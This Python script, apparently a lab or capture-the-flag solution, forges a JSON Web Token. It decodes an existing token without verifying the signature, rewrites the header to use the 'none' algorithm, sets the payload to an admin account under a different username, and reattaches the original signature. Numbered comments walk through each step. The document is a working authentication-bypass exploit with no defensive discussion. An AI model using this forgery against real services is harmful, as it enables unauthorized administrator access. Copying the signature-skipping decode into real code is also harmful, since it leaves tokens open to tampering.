
import jwt
import base64
encoded_jwt = b"eyJ0eXAiOiJKV1QiLCJhbGciOiJIUzI1NiJ9.eyJ1c2VybmFtZSI6ImF5dXNoIiwiYWRtaW4iOmZhbHNlfQ.5GipbSWvWFemajnxXIDyCaHTIGHGnNWWNtyj2ark6eo"
print(jwt.decode(encoded_jwt, algorithms=["HS256"], options={"verify_signature": False}))

header = "eyJ0eXAiOiJKV1QiLCJhbGciOiJIUzI1NiJ9"
payload = "eyJ1c2VybmFtZSI6ImF5dXNoIiwiYWRtaW4iOmZhbHNlfQ=="

base64_bytes = header.encode('ascii')
message_bytes = base64.b64decode(base64_bytes)
message = message_bytes.decode('ascii')
print(message)

base64_bytes = payload.encode('ascii')
message_bytes = base64.b64decode(base64_bytes)
message = message_bytes.decode('ascii')
print(message)

header_want = '''{"typ":"JWT","alg":"none"}'''
payload_want = '''{"username":"b00177246","admin":true}'''

base64_bytes = header_want.encode('ascii')
message_bytes = base64.b64encode(base64_bytes)
message = message_bytes.decode('ascii')
print(message)

message += "."

base64_bytes = payload_want.encode('ascii')
message_bytes = base64.b64encode(base64_bytes)
message += message_bytes.decode('ascii')

message += ".5GipbSWvWFemajnxXIDyCaHTIGHGnNWWNtyj2ark6eo"

print("token = ",message)

# Step 1: Decode the JWT without verifying the signature to inspect the content.
# Step 2: Decode the Base64-encoded header and payload from the original JWT to understand its structure.
# Step 3: Modify the header to use "alg": "none" and create a new payload with desired values.
# Step 4: Base64-encode the modified header and payload.
# Step 5: Append the original signature or a dummy signature to create the manipulated token.
